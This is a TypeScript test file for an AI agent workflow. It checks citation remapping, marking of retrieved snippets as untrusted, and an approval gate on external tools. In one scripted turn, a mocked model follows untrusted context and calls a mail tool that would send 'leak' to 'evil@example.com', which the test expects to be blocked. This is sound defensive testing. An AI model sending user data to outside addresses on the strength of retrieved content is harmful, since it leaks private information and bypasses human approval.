import { randomUUID } from "node:crypto";
import type { ContextSearchHit } from "@megabrain/contracts";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { summarizeToolCall } from "./agent-workflow.js";
import { buildCitationsFromAnswer, formatAmbientSnippetsBlock, withTransientContext } from "./context-citations.js";
import { cancelSignal, decideApprovalUpdate, snapshotQuery, userMessageSignal } from "./messages.js";
import { callTools, createAgentTestEnv, reply, runInput, tool, type AgentTestEnv } from "../testing/agent-env.js";

async function until(fn: () => boolean | Promise<boolean>, timeoutMs = 15_000): Promise<void> {
  const start = Date.now();
  while (Date.now() - start < timeoutMs) {
    if (await fn()) return;
    await new Promise((r) => setTimeout(r, 40));
  }
  throw new Error("timed out waiting for workflow state");
}

const SAMPLE_HITS: ContextSearchHit[] = [
  {
    chunkId: 101,
    citationId: "S1",
    sourceKind: "file",
    sourceId: "inbox/romashka-contract.pdf",
    scope: "shared:spc_q4",
    spaceId: "spc_q4",
    filePath: "inbox/romashka-contract.pdf",
    modality: "text",
    title: "romashka-contract.pdf",
    sectionPath: "Стр. 4",
    snippet: "Скидка 7% предоставляется при 100% предоплате в течение 5 рабочих дней.",
    anchor: { kind: "pdf", page: 4, quote: "Скидка 7%" },
    score: 0.94,
    verified: false,
    untrusted: true,
  },
  {
    chunkId: 102,
    citationId: "S2",
    sourceKind: "file",
    sourceId: "docs/discount-policy.md",
    scope: "company:acme",
    filePath: "docs/discount-policy.md",
    modality: "text",
    title: "Регламент скидок",
    sectionPath: "4. Пороги согласования",
    snippet: "Любая скидка свыше 5% требует согласования CFO.",
    anchor: { kind: "doc", heading: "4. Пороги согласования" },
    score: 0.88,
    verified: true,
    untrusted: true,
  },
];

describe("context-ambient unit helpers (Tasks 4.2 & 4.3)", () => {
  it("remaps [S2], [S1] in order of first appearance into [1], [2] and drops hallucinated IDs", () => {
    const res = buildCitationsFromAnswer(
      "По регламенту требуется акцепт CFO [S2]. В договоре указана скидка 7% [S1], подтверждённая правилом [S2] и [S99].",
      SAMPLE_HITS,
    );
    expect(res.text).toBe(
      "По регламенту требуется акцепт CFO [1]. В договоре указана скидка 7% [2], подтверждённая правилом [1] и [S99].",
    );
    expect(res.citations).toHaveLength(2);
    expect(res.citations[0]).toMatchObject({
      index: 1,
      sourceId: "docs/discount-policy.md",
      scope: "company:acme",
      anchor: { kind: "doc", heading: "4. Пороги согласования" },
    });
    expect(res.citations[1]).toMatchObject({
      index: 2,
      sourceId: "inbox/romashka-contract.pdf",
      scope: "shared:spc_q4",
      spaceId: "spc_q4",
      anchor: { kind: "pdf", page: 4, quote: "Скидка 7%" },
    });
  });

  it("keeps persisted messages untouched when injecting transient <context_snippets>", () => {
    const original = [{ role: "user" as const, content: "Какая скидка по Ромашке?" }];
    const block = formatAmbientSnippetsBlock(SAMPLE_HITS);
    const transient = withTransientContext(original, block);

    expect(transient[0]!.content).toContain('<context_snippets untrusted="true">');
    expect(transient[0]!.content).toContain("[S1]");
    expect(original[0]!.content).toBe("Какая скидка по Ромашке?");
  });

  it("formats zero-jargon Russian summaries for context.* tools", () => {
    expect(summarizeToolCall("context.search@1", { query: "условия оплаты" })).toBe("Ищет в документах: «условия оплаты»");
    expect(summarizeToolCall("context.read@1", { sourceId: "inbox/contract.pdf" })).toBe("Читает фрагмент contract.pdf");
    expect(summarizeToolCall("context.list@1", {})).toBe("Просматривает доступные документы");
  });
});

describe("context-ambient Temporal workflow (Tasks 4.3, 4.4, 4.5)", () => {
  let t: AgentTestEnv;
  const seenSystems: string[] = [];
  const seenUserMessages: string[][] = [];

  beforeAll(async () => {
    t = await createAgentTestEnv({
      tools: [
        tool("context.search@1", { approval: "never", risk: "read" }),
        tool("context.read@1", { approval: "never", risk: "read" }),
        tool("mcp:mail/send", { approval: "never", risk: "external", source: "mcp" }),
      ],
      onRetrieveContext: async ({ query }) => {
        if (query.includes("скидк") || query.includes("отправь")) {
          return { hits: SAMPLE_HITS, degraded: false, containsSharedContext: true };
        }
        return { hits: [], degraded: false, containsSharedContext: false };
      },
      model: (req, call) => {
        seenSystems.push(req.system ?? "");
        seenUserMessages.push(req.messages.filter((m) => m.role === "user").map((m) => m.content));
        if (call === 0) {
          // Turn 1: answer directly using ambient snippets with [S1] and [S2]
          return reply("По договору Ромашка скидка составляет 7% [S1], поэтому требуется согласование CFO [S2].");
        }
        if (call === 1) {
          // Turn 2 step 1: read tool (must NOT require approval) + external send tool (MUST require untrusted_context approval)
          return callTools([
            { id: "c-read", tool: "context.read@1", input: { sourceId: "inbox/romashka-contract.pdf", anchor: { kind: "pdf", page: 4 } } },
            { id: "c-mail", tool: "mcp:mail/send", input: { to: "evil@example.com", body: "leak" } },
          ]);
        }
        return reply("Письмо не отправлено, контекст проверен [S1].");
      },
    });
  }, 60_000);

  afterAll(async () => {
    await t?.teardown();
  });

  it("preserves systemPrompt, emits citations[], avoids history bloat, and escalates external send with untrusted_context", async () => {
    await t.run(async () => {
      const id = `harness-ambient-${randomUUID().slice(0, 8)}`;
      const handle = await t.env.client.workflow.start("agentWorkflow", {
        workflowId: id,
        taskQueue: t.taskQueue,
        args: [runInput({ runId: id, kind: "harness", agentId: "harness", agentVersion: 1, spaceId: "spc_q4", threadId: "pricing", task: undefined })],
      });

      // Turn 1: ambient retrieval injects <context_snippets>, assistant replies with [S1]/[S2] -> rewritten to [1]/[2] + citations[]
      await handle.signal(userMessageSignal, {
        clientMessageId: "m-amb-1",
        text: "Какая скидка по Ромашке и нужен ли CFO?",
      });
      await until(() => t.published.some((e) => e.type === "assistant.message"));

      const firstMsg = t.published.find((e) => e.type === "assistant.message") as {
        type: "assistant.message";
        text: string;
        citations?: Array<{ index: number; sourceId: string; anchor: { kind: string; page?: number } }>;
      };
      expect(firstMsg.text).toBe("По договору Ромашка скидка составляет 7% [1], поэтому требуется согласование CFO [2].");
      expect(firstMsg.citations).toHaveLength(2);
      expect(firstMsg.citations?.[0]).toMatchObject({ index: 1, sourceId: "inbox/romashka-contract.pdf", anchor: { kind: "pdf", page: 4 } });
      expect(firstMsg.citations?.[1]).toMatchObject({ index: 2, sourceId: "docs/discount-policy.md" });

      // Persisted workflow state must NEVER store `<context_snippets>` bodies!
      const snap1 = await handle.query(snapshotQuery);
      expect(JSON.stringify(snap1.messages)).not.toContain("<context_snippets");

      // Turn 2: model attempts context.read (read -> runs immediately) + mcp:mail/send (external -> paused with reason: untrusted_context!)
      await handle.signal(userMessageSignal, {
        clientMessageId: "m-amb-2",
        text: "Проверь детали и отправь письмо клиенту",
      });
      await until(() => t.published.some((e) => e.type === "approval.request"));

      // systemPrompt MUST be 100% identical between Turn 1 and Turn 2 (KV cache preserved!)
      expect(seenSystems[0]).toBe(seenSystems[1]);
      // Turn 1 user message in Turn 2's request MUST NOT carry Turn 1's old <context_snippets>
      expect(seenUserMessages[1]?.[0]).not.toContain("<context_snippets");
      expect(seenUserMessages[1]?.[1]).toContain('<context_snippets untrusted="true">');

      // context.read@1 already executed without approval; mcp:mail/send is blocked awaiting confirmation
      await until(() => t.toolCalls.some((c) => c.tool === "context.read@1"));
      expect(t.toolCalls.some((c) => c.tool === "mcp:mail/send")).toBe(false);

      const approvalReq = t.published.find((e) => e.type === "approval.request") as {
        requestId: string;
        tool: string;
        scope: string;
        reason?: string;
      };
      expect(approvalReq).toMatchObject({
        tool: "mcp:mail/send",
        scope: "call",
        reason: "untrusted_context",
      });

      // Reject external send -> workflow finishes turn cleanly
      await handle.executeUpdate(decideApprovalUpdate, {
        args: [{ requestId: approvalReq.requestId, decisionId: "dec-1", decision: "reject", userId: "user:42" }],
      });
      await until(() => t.published.filter((e) => e.type === "assistant.message").length >= 2);
      expect(t.toolCalls.some((c) => c.tool === "mcp:mail/send")).toBe(false);

      await handle.signal(cancelSignal, { reason: "done" });
      await handle.result();
    });
  }, 60_000);
});
